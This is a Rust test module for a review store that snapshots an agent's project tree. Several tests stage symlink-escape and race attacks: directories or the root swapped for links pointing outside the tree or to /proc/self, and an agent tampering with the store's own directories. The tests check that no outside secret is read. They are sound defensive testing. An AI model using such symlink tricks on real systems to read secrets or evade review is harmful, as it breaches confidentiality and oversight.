    #[cfg(unix)]
    #[test]
    fn a_parent_directory_symlinked_outside_the_root_is_not_read_through() {
        let env = Env::new("review-782-parent-link");
        env.write("src/a.c", "int a;\n");
        env.write("d/x.c", "int x;\n");
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        let outside = env.workspace.join("outside");
        fs::create_dir_all(&outside).unwrap();
        fs::write(outside.join("x.c"), "OUTSIDE_SECRET_TEXT\n").unwrap();
        fs::remove_dir_all(env.root.join("d")).unwrap();
        std::os::unix::fs::symlink(&outside, env.root.join("d")).unwrap();
        env.write("src/a.c", "int a = 1;\n");
        let v = live_view(&mut store);
        let shown = shown_paths(&v);
        assert!(shown.contains(&"d/x.c:Deleted".to_string()), "{shown:?}");
        assert!(shown.contains(&"src/a.c:Modified".to_string()), "{shown:?}");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        assert_eq!(store_holds(&env.review, b"OUTSIDE_SECRET_TEXT"), None);
    }

    /// Tester probe 786k: an index path under a directory replaced by a symlink to
    /// `/proc/self` would read control's own environment; it is not a file of the tree
    /// (#782).
    #[cfg(unix)]
    #[test]
    fn a_parent_directory_symlinked_to_proc_self_is_not_read_through() {
        let env = Env::new("review-782-proc-self");
        env.write("src/a.c", "int a;\n");
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("p/environ", "x\n");
        git(&env.root, None, &["add", "p/environ"]).unwrap();
        fs::remove_dir_all(env.root.join("p")).unwrap();
        std::os::unix::fs::symlink("/proc/self", env.root.join("p")).unwrap();
        env.write("src/a.c", "int a = 1;\n");
        let v = live_view(&mut store);
        assert_eq!(shown_paths(&v), ["src/a.c:Modified"]);
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        assert!(!env.review.join("projects/p1/revs/rev-1/tree/p").exists());
    }

    /// A directory swapped for a symlink between the scan listing a path and reading it
    /// (here, after its directories were opened): the file is read from the directory
    /// that was opened, never through the link; afterwards it is not a file of the tree
    /// (#782).
    #[cfg(unix)]
    #[test]
    fn a_parent_directory_swapped_for_a_symlink_mid_read_is_not_read_through() {
        let env = Env::new("review-782-parent-swap");
        env.write("d/x.c", "int inside;\n");
        let outside = env.workspace.join("outside");
        fs::create_dir_all(&outside).unwrap();
        fs::write(outside.join("x.c"), "OUTSIDE_SECRET_TEXT\n").unwrap();
        let root = env.root.clone();
        crate::beneath::TEST_BEFORE_OPEN.with(|h| {
            *h.borrow_mut() = Some(Box::new(move |rel: &str| {
                if rel == "d/x.c" && !root.join("d.old").exists() {
                    fs::rename(root.join("d"), root.join("d.old")).unwrap();
                    std::os::unix::fs::symlink(&outside, root.join("d")).unwrap();
                }
            }));
        });
        let scanned = scan_path(beneath::Base::plain(&env.root), "d/x.c", true);
        crate::beneath::TEST_BEFORE_OPEN.with(|h| *h.borrow_mut() = None);
        assert!(env.root.join("d.old").is_dir(), "the swap ran");
        let entry = scanned
            .unwrap()
            .expect("read from the directory opened before the swap");
        assert_eq!(entry.hash, crate::human_sig::sha256_hex(b"int inside;\n"));
        assert!(scan_path(beneath::Base::plain(&env.root), "d/x.c", true)
            .unwrap()
            .is_none());
    }

    /// Tester probe 786k: a `.git` in the project that is not a repository (an empty
    /// directory) must not make git use a repository above the project (#782).
    #[test]
    fn git_does_not_use_a_repository_above_the_project() {
        let env = Env::new("review-782-ceiling");
        env.write("src/a.c", "int a;\n");
        git(&env.workspace, None, &["init", "-q"]).unwrap();
        git(&env.workspace, None, &["add", "-A"]).unwrap();
        git(&env.workspace, None, &["commit", "-q", "-m", "outer"]).unwrap();
        fs::create_dir_all(env.root.join(".git")).unwrap();
        assert_eq!(read_git_head(&env.root), None);
        assert_eq!(git_listed_paths(&env.root, None), None);
    }

    /// A file control may not read fails the view with a message naming it (#782).
    #[cfg(unix)]
    #[test]
    fn an_unreadable_project_file_is_named_in_the_error() {
        use std::os::unix::fs::PermissionsExt;
        let env = Env::new("review-782-mode000");
        env.write("src/a.c", "int a;\n");
        let head = env.commit_all();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, Some(&head), &IrGraph::new())
            .unwrap();
        env.write("src/locked.c", "int l;\n");
        let locked = env.root.join("src/locked.c");
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o000)).unwrap();
        if fs::File::open(&locked).is_ok() {
            // Permission checks do not apply here (CAP_DAC_OVERRIDE).
            return;
        }
        store.mark_dirty();
        let err = store
            .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
            .unwrap_err();
        fs::set_permissions(&locked, fs::Permissions::from_mode(0o644)).unwrap();
        assert!(
            err.body.to_string().contains("src/locked.c"),
            "{}",
            err.body
        );
    }

    /// Tester probe 786l: the project root replaced by a symlink after the review started
    /// (to a tree outside the project, or to `/proc/self`), with a git baseline and with
    /// none. Nothing is read from it: the view and `project` answer `409 root_replaced`
    /// and nothing from outside reaches the store. With the original directory back, the
    /// project works as before (#782).
    #[cfg(unix)]
    #[test]
    fn a_project_root_replaced_by_a_symlink_is_not_read() {
        for (git, target) in [(false, None), (true, None), (false, Some("/proc/self"))] {
            let env = Env::new("review-782-root-swap");
            env.write("src/a.c", "int a;\n");
            let head = git.then(|| env.commit_all());
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, head.as_deref(), &IrGraph::new())
                .unwrap();
            env.write("src/a.c", "int a = 1;\n");
            assert_eq!(shown_paths(&live_view(&mut store)), ["src/a.c:Modified"]);
            let outside = env.workspace.join("outside");
            fs::create_dir_all(outside.join("src")).unwrap();
            fs::write(outside.join("src/a.c"), "OUTSIDE_SECRET_TEXT\n").unwrap();
            let real = env.workspace.join("projects/p1.real");
            fs::rename(&env.root, &real).unwrap();
            let link_to = target.map(PathBuf::from).unwrap_or_else(|| outside.clone());
            std::os::unix::fs::symlink(&link_to, &env.root).unwrap();
            store.mark_dirty();
            let err = store
                .view(&IrGraph::new(), Vec::new(), ViewQuery::default())
                .unwrap_err();
            assert_eq!(
                (err.status, reason(&err)),
                (409, "root_replaced"),
                "git={git}"
            );
            let err = store
                .propose(&IrGraph::new(), &[], &args("fix bound"))
                .unwrap_err();
            assert_eq!(
                (err.status, reason(&err)),
                (409, "root_replaced"),
                "git={git}"
            );
            assert_eq!(store_holds(&env.review, b"OUTSIDE_SECRET_TEXT"), None);

            fs::remove_file(&env.root).unwrap();
            fs::rename(&real, &env.root).unwrap();
            let v = live_view(&mut store);
            assert_eq!(shown_paths(&v), ["src/a.c:Modified"], "git={git}");
            assert_eq!(v.tree_sha256.len(), 64);
            store
                .propose(&IrGraph::new(), &[], &args("fix bound"))
                .unwrap();
        }
    }

    /// Tester probe 786l: a root that is, or passes through, a symlink is refused when
    /// the review is registered, wherever it points (#782).
    #[cfg(unix)]
    #[test]
    fn a_symlinked_root_is_refused_at_registration() {
        let env = Env::new("review-782-root-link");
        env.write("src/a.c", "int a;\n");
        let outside = env.workspace.parent().unwrap().join("outside_ws");
        fs::create_dir_all(outside.join("src")).unwrap();
        fs::write(outside.join("src/a.c"), "OUTSIDE_SECRET_TEXT\n").unwrap();
        let projects = env.workspace.join("projects");
        for (name, target) in [
            ("to-outside", outside.clone()),
            ("to-proc", PathBuf::from("/proc/self/net")),
            ("to-p1", env.root.clone()),
        ] {
            std::os::unix::fs::symlink(&target, projects.join(name)).unwrap();
        }
        let mut store = env.signed_store();
        for root in [
            projects.join("to-outside"),
            projects.join("to-outside/src"),
            projects.join("to-proc"),
            projects.join("to-p1"),
        ] {
            let err = store
                .register_session("p1", &root, None, &IrGraph::new())
                .unwrap_err();
            assert_eq!(err.status, 400, "{}: {}", root.display(), err.body);
        }
        assert_eq!(store_holds(&env.review, b"OUTSIDE_SECRET_TEXT"), None);
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
    }

    /// Tester probe 786l: the agent can write the review store. `baseline/`, a
    /// revision's `tree/` or a directory in it replaced by a symlink is not read: no
    /// view or patch shows what it points to (#782).
    #[cfg(unix)]
    #[test]
    fn store_directories_replaced_by_symlinks_are_not_read() {
        for which in ["baseline", "revs/rev-1/tree", "revs/rev-1/tree/src"] {
            let env = Env::new("review-782-store-link");
            env.write("src/a.c", "int a;\n");
            let head = env.commit_all();
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, Some(&head), &IrGraph::new())
                .unwrap();
            env.write("src/a.c", "int a = 1;\n");
            store
                .propose(&IrGraph::new(), &[], &args("fix bound"))
                .unwrap();
            let outside = env.workspace.join("outside");
            fs::create_dir_all(outside.join("src")).unwrap();
            fs::write(outside.join("src/a.c"), "OUTSIDE_SECRET_TEXT\n").unwrap();
            let dir = env.review.join("projects/p1").join(which);
            let target = if which.ends_with("src") {
                outside.join("src")
            } else {
                outside.clone()
            };
            fs::rename(&dir, dir.with_extension("real")).unwrap();
            std::os::unix::fs::symlink(&target, &dir).unwrap();
            for rev in [None, Some(1)] {
                store.mark_dirty();
                let query = ViewQuery {
                    rev,
                    ..ViewQuery::default()
                };
                if let Ok(v) = store.view(&IrGraph::new(), Vec::new(), query) {
                    let shown = serde_json::to_string(&v).unwrap();
                    assert!(
                        !shown.contains("OUTSIDE_SECRET_TEXT"),
                        "{which} rev={rev:?}"
                    );
                }
            }
            if let Ok(patch) = store.patch(DiffScope::Cumulative, Some(1)) {
                assert!(!patch.contains("OUTSIDE_SECRET_TEXT"), "{which}");
            }
        }
    }

    /// #825: a project root that is gone is not an empty tree whose change set deletes
    /// everything. The view, patch, export and `project` answer `409 root_missing`; with
    /// the root back, the project works as before.
    #[test]
    fn a_missing_project_root_is_not_read_as_empty() {
        for git in [false, true] {
            let env = Env::new("review-825-root-missing");
            env.write("src/a.c", "int a;\n");
            let head = git.then(|| env.commit_all());
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, head.as_deref(), &IrGraph::new())
                .unwrap();
            env.write("src/a.c", "int a = 1;\n");
            let before = live_view(&mut store);
            assert_eq!(shown_paths(&before), ["src/a.c:Modified"], "git={git}");

            let away = env.workspace.join("p1.away");
            fs::rename(&env.root, &away).unwrap();
            store.mark_dirty();
            let got = |e: ReviewError| (e.status, reason(&e).to_string());
            let want = (409, "root_missing".to_string());
            let view = store.view(&IrGraph::new(), Vec::new(), ViewQuery::default());
            assert_eq!(got(view.unwrap_err()), want, "git={git}");
            let patch = store.patch(DiffScope::Cumulative, None);
            assert_eq!(got(patch.unwrap_err()), want, "git={git}");
            let export = store.export_files("p1", 1, "x");
            assert_eq!(got(export.unwrap_err()), want, "git={git}");
            let proposed = store.propose(&IrGraph::new(), &[], &args("fix bound"));
            assert_eq!(got(proposed.unwrap_err()), want, "git={git}");
            assert_eq!(store.latest_rev(), 0, "nothing was frozen");

            fs::rename(&away, &env.root).unwrap();
            let after = live_view(&mut store);
            assert_eq!(shown_paths(&after), ["src/a.c:Modified"], "git={git}");
            assert_eq!(after.tree_sha256, before.tree_sha256, "git={git}");
            store
                .propose(&IrGraph::new(), &[], &args("fix bound"))
                .unwrap();
        }
    }

    /// Moves `root` to `away` when the scan opens its `from`-th file under `src/`, and
    /// back at the `to`-th (#825).
    fn move_root_mid_scan(root: &Path, away: &Path, from: usize, to: Option<usize>) {
        let (root, away) = (root.to_path_buf(), away.to_path_buf());
        let seen = std::rc::Rc::new(std::cell::Cell::new(0usize));
        crate::beneath::TEST_BEFORE_OPEN.with(|h| {
            *h.borrow_mut() = Some(Box::new(move |rel: &str| {
                if !rel.starts_with("src/") {
                    return;
                }
                seen.set(seen.get() + 1);
                if seen.get() == from {
                    fs::rename(&root, &away).unwrap();
                }
                if Some(seen.get()) == to {
                    fs::rename(&away, &root).unwrap();
                }
            }));
        });
    }

    fn clear_scan_hook() {
        crate::beneath::TEST_BEFORE_OPEN.with(|h| *h.borrow_mut() = None);
    }

    /// #825: a root moved away in the middle of a scan never gives a change set in which
    /// the files read after the move are Deleted. Moved away and back, the scan read the
    /// whole root and the view is the same as before; moved away and left there, the
    /// view and `project` answer `409 root_missing` and nothing is frozen.
    #[test]
    fn a_root_moved_away_mid_scan_is_never_a_partial_deleted_set() {
        for git in [false, true] {
            let env = Env::new("review-825-mid-scan");
            let files: Vec<String> = (0..20).map(|i| format!("src/f{i:02}.c")).collect();
            for f in &files {
                env.write(f, "int a;\n");
            }
            let head = git.then(|| env.commit_all());
            let mut store = env.signed_store();
            store
                .register_session("p1", &env.root, head.as_deref(), &IrGraph::new())
                .unwrap();
            for f in &files {
                env.write(f, "int a = 1;\n");
            }
            let before = live_view(&mut store);
            let all: Vec<String> = files.iter().map(|f| format!("{f}:Modified")).collect();
            assert_eq!(shown_paths(&before), all, "git={git}");
            assert_eq!(before.tree_sha256.len(), 64, "git={git}");
            let away = env.workspace.join("p1.away");

            move_root_mid_scan(&env.root, &away, 5, Some(12));
            store.mark_dirty();
            let view = store.view(&IrGraph::new(), Vec::new(), ViewQuery::default());
            clear_scan_hook();
            let view = view.unwrap();
            assert_eq!(shown_paths(&view), all, "git={git}");
            assert_eq!(view.tree_sha256, before.tree_sha256, "git={git}");

            let got = |e: ReviewError| (e.status, reason(&e).to_string());
            let want = (409, "root_missing".to_string());
            move_root_mid_scan(&env.root, &away, 5, None);
            store.mark_dirty();
            let view = store.view(&IrGraph::new(), Vec::new(), ViewQuery::default());
            clear_scan_hook();
            assert_eq!(got(view.unwrap_err()), want, "git={git}");
            fs::rename(&away, &env.root).unwrap();

            move_root_mid_scan(&env.root, &away, 5, None);
            let proposed = store.propose(&IrGraph::new(), &[], &args("fix bound"));
            clear_scan_hook();
            assert_eq!(got(proposed.unwrap_err()), want, "git={git}");
            assert_eq!(store.latest_rev(), 0, "nothing was frozen, git={git}");
            fs::rename(&away, &env.root).unwrap();

            store
                .propose(&IrGraph::new(), &[], &args("fix bound"))
                .unwrap();
            store.mark_dirty();
            let query = ViewQuery {
                rev: Some(1),
                ..ViewQuery::default()
            };
            let rev1 = store.view(&IrGraph::new(), Vec::new(), query).unwrap();
            assert_eq!(shown_paths(&rev1), all, "git={git}");
            assert_eq!(rev1.tree_sha256, before.tree_sha256, "git={git}");
        }
    }

    /// Runs `act` once, when `rel` is opened for the `nth` time (#825).
    fn on_nth_open(rel: &'static str, nth: usize, act: impl Fn() + 'static) {
        let seen = std::rc::Rc::new(std::cell::Cell::new(0usize));
        crate::beneath::TEST_BEFORE_OPEN.with(|h| {
            *h.borrow_mut() = Some(Box::new(move |r: &str| {
                if r == rel {
                    seen.set(seen.get() + 1);
                    if seen.get() == nth {
                        act();
                    }
                }
            }));
        });
    }

    fn rev_dir_names(env: &Env) -> Vec<String> {
        let mut names: Vec<String> = fs::read_dir(env.review.join("projects/p1/revs"))
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        names.sort();
        names
    }

    /// #825: a `project` that fails while it copies the tree (a file deleted, or the
    /// root moved away, in the middle of the copy) leaves no revision directory and no
    /// stage behind, and deleting the last revision still deletes the real one.
    #[test]
    fn a_failed_freeze_leaves_no_revision_directory() {
        for git in [false, true] {
            for case in ["file deleted", "root moved away"] {
                let env = Env::new("review-825-failed-freeze");
                let files: Vec<String> = (0..10).map(|i| format!("src/f{i:02}.c")).collect();
                for f in &files {
                    env.write(f, "int a;\n");
                }
                let head = git.then(|| env.commit_all());
                let mut store = env.signed_store();
                store
                    .register_session("p1", &env.root, head.as_deref(), &IrGraph::new())
                    .unwrap();
                env.write("src/f00.c", "int a = 1;\n");
                store
                    .propose(&IrGraph::new(), &[], &args("fix bound"))
                    .unwrap();
                for f in &files {
                    env.write(f, "int a = 2;\n");
                }

                // The scan opens src/f00.c once; the copy into the revision is the second.
                let (root, away) = (env.root.clone(), env.workspace.join("p1.away"));
                let last = env.root.join("src/f09.c");
                match case {
                    "file deleted" => on_nth_open("src/f00.c", 2, move || {
                        fs::remove_file(&last).unwrap();
                    }),
                    _ => on_nth_open("src/f00.c", 2, move || {
                        fs::rename(&root, &away).unwrap();
                    }),
                }
                let proposed = store.propose(&IrGraph::new(), &[], &args("fix bound"));
                clear_scan_hook();
                let err = proposed.unwrap_err();
                if case == "root moved away" {
                    assert_eq!((err.status, reason(&err)), (409, "root_missing"));
                    fs::rename(env.workspace.join("p1.away"), &env.root).unwrap();
                }
                assert_eq!(store.latest_rev(), 1, "git={git} {case}");
                assert_eq!(rev_dir_names(&env), ["rev-1"], "git={git} {case}");

                let deleted = store.delete_last_revision().unwrap();
                assert_eq!(deleted["deleted_revision"], 1, "git={git} {case}");
                assert_eq!(store.latest_rev(), 0, "git={git} {case}");
                assert!(rev_dir_names(&env).is_empty(), "git={git} {case}");
            }
        }
    }

    /// #825: a `rev-N` directory without a `rev.json` (left by an older build's failed
    /// freeze) is not a revision: deleting the last revision deletes the real one.
    #[test]
    fn a_revision_directory_without_its_record_is_not_the_last_revision() {
        let env = Env::new("review-825-stray-rev");
        env.write("src/a.c", "int a;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", "int a = 1;\n");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        fs::create_dir_all(env.review.join("projects/p1/revs/rev-2/tree")).unwrap();
        let deleted = store.delete_last_revision().unwrap();
        assert_eq!(deleted["deleted_revision"], 1);
        assert_eq!(store.latest_rev(), 0);
        env.write("src/a.c", "int a = 2;\n");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        assert_eq!(store.latest_rev(), 1);
    }

    /// #825 follow-up: stage directories a crashed propose left (`.rev-N.tmp-<pid>`)
    /// are swept when the session is registered again; revisions and other names stay.
    #[test]
    fn registering_again_sweeps_stale_stage_directories() {
        let env = Env::new("review-825-sweep");
        env.write("src/a.c", "int a;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", "int a = 1;\n");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        let revs = env.review.join("projects/p1/revs");
        // Pids of processes that have exited: a live one's stage is left (#898).
        let dead = dead_pid();
        fs::create_dir_all(revs.join(format!(".rev-2.tmp-{dead}/tree/src"))).unwrap();
        fs::write(revs.join(format!(".rev-2.tmp-{dead}/tree/src/a.c")), "x").unwrap();
        fs::write(revs.join(format!(".rev-3.tmp-{dead}")), "x").unwrap();
        fs::create_dir_all(revs.join(format!(".rev-5.del-{dead}-2"))).unwrap();
        // Not stage names: kept.
        fs::create_dir_all(revs.join(".rev-x.tmp-1")).unwrap();
        fs::create_dir_all(revs.join("notes.tmp-1")).unwrap();
        // A stage that is a link goes as the link; what it points at stays.
        let outside = env.workspace.join("outside");
        fs::create_dir_all(&outside).unwrap();
        fs::write(outside.join("keep"), "x").unwrap();
        std::os::unix::fs::symlink(&outside, revs.join(format!(".rev-4.tmp-{dead}"))).unwrap();
        for good in [
            ".rev-12.tmp-345",
            ".rev-12.tmp-345-2",
            ".rev-3.del-7",
            ".rev-3.del-7-1",
        ] {
            assert!(is_stage_name(good), "{good}");
        }
        for bad in [
            ".rev-.tmp-1",
            ".rev-1.tmp-",
            ".rev-1.tmp-1x",
            ".rev-1.tmp-1-",
            ".rev-1.tmp-1-x",
            ".rev-1.tmp-2.tmp-3",
            ".rev-1.del-",
            ".rev-1.gone-1",
            "rev-1",
            ".rev-1",
        ] {
            assert!(!is_stage_name(bad), "{bad}");
        }

        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        assert_eq!(
            rev_dir_names(&env),
            [".rev-x.tmp-1", "notes.tmp-1", "rev-1"],
            "stages swept"
        );
        assert!(outside.join("keep").is_file());
        assert_eq!(store.latest_rev(), 1);
    }

    /// The pid of a process that has exited.
    fn dead_pid() -> u32 {
        let mut child = Command::new("true").spawn().unwrap();
        let pid = child.id();
        child.wait().unwrap();
        pid
    }

    /// #898: a stage that cannot be removed (a read-only directory inside it) never
    /// fails registering the session again: it is logged, counted and left, the rest
    /// are swept, and `propose` takes a fresh stage name beside one of its own pid that
    /// it cannot clear.
    #[test]
    fn a_stage_that_cannot_be_removed_never_fails_registration() {
        use std::os::unix::fs::PermissionsExt;
        let env = Env::new("review-898-stuck-stage");
        env.write("src/a.c", "int a;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", "int a = 1;\n");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        let revs = env.review.join("projects/p1/revs");
        let dead = dead_pid();
        let stuck = revs.join(format!(".rev-8.tmp-{dead}"));
        fs::create_dir_all(stuck.join("ro")).unwrap();
        fs::write(stuck.join("ro/f"), "x").unwrap();
        fs::create_dir_all(revs.join(format!(".rev-9.tmp-{dead}"))).unwrap();
        // This process's own stage for the next revision, stuck the same way.
        let own = revs.join(format!(".rev-2.tmp-{}", std::process::id()));
        fs::create_dir_all(own.join("ro")).unwrap();
        fs::write(own.join("ro/f"), "x").unwrap();
        let read_only = |dir: &Path, mode| {
            fs::set_permissions(dir.join("ro"), fs::Permissions::from_mode(mode)).unwrap()
        };
        read_only(&stuck, 0o555);
        read_only(&own, 0o555);
        // Root removes it anyway: then only the registration is checked.
        let enforced = fs::remove_file(stuck.join("ro/f")).is_err();

        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .expect("a stuck stage does not fail the registration");
        assert_eq!(store.latest_rev(), 1);
        let names = rev_dir_names(&env);
        assert!(!names.contains(&format!(".rev-9.tmp-{dead}")), "{names:?}");
        if enforced {
            assert!(stuck.is_dir() && own.is_dir(), "{names:?}");
            let again = sweep_stale_stages(&env.review.join("projects/p1"), |_| false);
            assert_eq!(again.failed, 2, "{again:?}");
            assert_eq!(again.removed, 0, "{again:?}");
            // `propose` builds revision 2 under a fresh name and renames it in place.
            env.write("src/a.c", "int a = 2;\n");
            store
                .propose(&IrGraph::new(), &[], &args("fix bound again"))
                .expect("a stuck stage of this pid does not fail propose");
            assert_eq!(store.latest_rev(), 2);
            assert!(revs.join("rev-2/rev.json").is_file());
        } else {
            eprintln!("running as root: a read-only directory does not stop removal");
        }
        read_only(&stuck, 0o755);
        read_only(&own, 0o755);
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        let names = rev_dir_names(&env);
        assert!(!names.iter().any(|n| n.starts_with(".rev-")), "{names:?}");
    }

    /// Not a test of its own: the "another control process" that
    /// [`a_stage_of_another_live_process_is_left_alone`] starts, this same binary
    /// running only this, which sleeps until it is killed.
    #[test]
    #[ignore = "helper process for a_stage_of_another_live_process_is_left_alone"]
    fn helper_another_control_process() {
        std::thread::sleep(std::time::Duration::from_secs(60));
    }

    /// This same test binary, running [`helper_another_control_process`]: a live
    /// process of this program other than this one.
    fn another_control_process() -> std::process::Child {
        Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "review::tests::helper_another_control_process",
                "--ignored",
                "--test-threads=1",
            ])
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .unwrap()
    }

    /// #898: a stage whose pid is a live process of this program other than this one
    /// may be another control process writing it: the sweep leaves it; once that
    /// process is gone it goes. A live pid an unrelated program holds (a pid reused
    /// since the crash) keeps nothing.
    #[test]
    fn a_stage_of_another_live_process_is_left_alone() {
        let env = Env::new("review-898-live-stage");
        env.write("src/a.c", "int a;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        let revs = env.review.join("projects/p1/revs");
        let mut other = another_control_process();
        let live = revs.join(format!(".rev-1.tmp-{}", other.id()));
        fs::create_dir_all(live.join("tree")).unwrap();
        let mut unrelated = Command::new("sleep").arg("60").spawn().unwrap();
        let reused = revs.join(format!(".rev-1.tmp-{}", unrelated.id()));
        fs::create_dir_all(reused.join("tree")).unwrap();
        let dead = revs.join(format!(".rev-1.tmp-{}", dead_pid()));
        fs::create_dir_all(&dead).unwrap();
        let own = revs.join(format!(".rev-1.tmp-{}", std::process::id()));
        fs::create_dir_all(&own).unwrap();

        let swept = sweep_stale_stages(&env.review.join("projects/p1"), |_| false);
        unrelated.kill().unwrap();
        unrelated.wait().unwrap();
        assert_eq!(
            swept,
            Swept {
                removed: 3,
                failed: 0,
                live: 1,
                held: 0,
            }
        );
        assert!(live.join("tree").is_dir() && !dead.exists() && !own.exists());
        assert!(
            !reused.exists(),
            "a pid another program holds keeps no stage"
        );
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        assert!(live.is_dir(), "kept while its process runs");

        other.kill().unwrap();
        other.wait().unwrap();
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        assert!(!live.exists(), "swept once its process is gone");
    }

    /// #898: `delete_last_revision` moves the revision aside, checks the root again and
    /// only then deletes it; a failed second check moves it back whole and is the
    /// error. No tombstone is left either way.
    #[test]
    fn a_delete_whose_second_root_check_fails_puts_the_revision_back() {
        let env = Env::new("review-898-tombstone");
        let revs = env.workspace.join("revs");
        let dir = revs.join("rev-3");
        fs::create_dir_all(dir.join("tree/src")).unwrap();
        fs::write(dir.join("rev.json"), "{}").unwrap();
        fs::write(dir.join("tree/src/a.c"), "int a;\n").unwrap();
        let tomb = free_stage(&revs, 3, "del").unwrap();
        assert!(is_stage_name(&tomb.file_name().unwrap().to_string_lossy()));

        let gone = || Err(root_missing("the project root /p is gone"));
        let err = delete_aside(&dir, &tomb, gone).unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "root_missing"));
        assert_eq!(fs::read(dir.join("tree/src/a.c")).unwrap(), b"int a;\n");
        assert!(dir.join("rev.json").is_file() && !tomb.exists());

        // While moved aside it is not a revision, and the check sees it so.
        let seen = std::cell::Cell::new(false);
        delete_aside(&dir, &tomb, || {
            seen.set(!dir.exists() && tomb.join("rev.json").is_file());
            Ok(())
        })
        .unwrap();
        assert!(seen.get(), "the check ran with the revision moved aside");
        assert!(!dir.exists() && !tomb.exists());

        // Through the store: deleted, and no tombstone left in `revs/`.
        let env = Env::new("review-898-tombstone-store");
        env.write("src/a.c", "int a;\n");
        let mut store = env.signed_store();
        store
            .register_session("p1", &env.root, None, &IrGraph::new())
            .unwrap();
        env.write("src/a.c", "int a = 1;\n");
        store
            .propose(&IrGraph::new(), &[], &args("fix bound"))
            .unwrap();
        store.delete_last_revision().unwrap();
        assert_eq!(rev_dir_names(&env), Vec::<String>::new());
    }

    /// The pid-reuse check: this process and another of this same binary run this
    /// program; `sleep` and pid 1 here (the test runs under an init, or is pid 1's
    /// child) do not, unless pid 1 is this binary.
    #[test]
    fn only_a_process_of_this_program_counts_as_another_control_process() {
        let mut other = another_control_process();
        let mut sleep = Command::new("sleep").arg("60").spawn().unwrap();
        let (same, unrelated) = (
            runs_this_program(&other.id().to_string()),
            runs_this_program(&sleep.id().to_string()),
        );
        for child in [&mut other, &mut sleep] {
            child.kill().unwrap();
            child.wait().unwrap();
        }
        assert!(runs_this_program("self"));
        assert!(same, "another process of this binary");
        assert!(!unrelated, "sleep is another program");
        let exe = fs::read_link("/proc/1/exe").ok();
        if exe.is_some() && exe != fs::read_link("/proc/self/exe").ok() {
            assert!(!runs_this_program("1"));
        }
        // A binary replaced on disk since it started still counts as itself.
        assert!(!stage_of_another_live_process(&format!(
            ".rev-1.tmp-{}",
            std::process::id()
        )));
    }

    /// A revision directory `revs/rev-3` with a `rev.json` and one tree file.
    fn rev3(revs: &Path) -> PathBuf {
        let dir = revs.join("rev-3");
        fs::create_dir_all(dir.join("tree/src")).unwrap();
        fs::write(dir.join("rev.json"), "{}").unwrap();
        fs::write(dir.join("tree/src/a.c"), "int a;\n").unwrap();
        dir
    }

    /// #898 testing: the second root check fails and the revision cannot be moved back
    /// because something made a non-empty `rev-3` meanwhile. It is moved to
    /// `rev-3.orphan-<secs>`, the error names it, and no sweep removes it.
    #[test]
    fn a_failed_rollback_leaves_the_revision_under_an_orphan_name() {
        let env = Env::new("review-825-orphan");
        let revs = env.workspace.join("revs");
        let dir = rev3(&revs);
        let tomb = free_stage(&revs, 3, "del").unwrap();
        let err = delete_aside(&dir, &tomb, || {
            fs::create_dir_all(dir.join("squatter")).unwrap();
            Err(root_missing("the project root /p is gone"))
        })
        .unwrap_err();
        assert_eq!((err.status, reason(&err)), (409, "root_missing"));
        let orphan = err.body["orphaned_revision"]
            .as_str()
            .expect("named")
            .to_string();
        assert!(orphan.starts_with("revs/rev-3.orphan-"), "{orphan}");
        assert!(err.body.get("stranded_revision").is_none());
        let orphan = env.workspace.join(&orphan);
        assert_eq!(fs::read(orphan.join("tree/src/a.c")).unwrap(), b"int a;\n");
        assert!(orphan.join("rev.json").is_file() && !tomb.exists());

        let swept = sweep_stale_stages(&env.workspace, |_| true);
        assert_eq!(swept, Swept::default());
        assert!(
            orphan.join("rev.json").is_file(),
            "no sweep removes an orphan"
        );
        assert_eq!(
            stored_revision_numbers(&env.workspace).unwrap(),
            Vec::<u32>::new()
        );

        // A second orphan (of the same second, mostly) takes a free name beside the first.
        let revs2 = env.workspace.join("revs2");
        let mut orphans = Vec::new();
        for _ in 0..2 {
            let dir = rev3(&revs2);
            let tomb = free_stage(&revs2, 3, "del").unwrap();
            fs::rename(&dir, &tomb).unwrap();
            orphans.push(move_to_orphan(&dir, &tomb).unwrap());
            assert!(!tomb.exists() && !dir.exists());
        }
        assert_ne!(orphans[0], orphans[1]);
        assert!(
            orphans.iter().all(|o| o.join("rev.json").is_file()),
            "{orphans:?}"
        );
    }

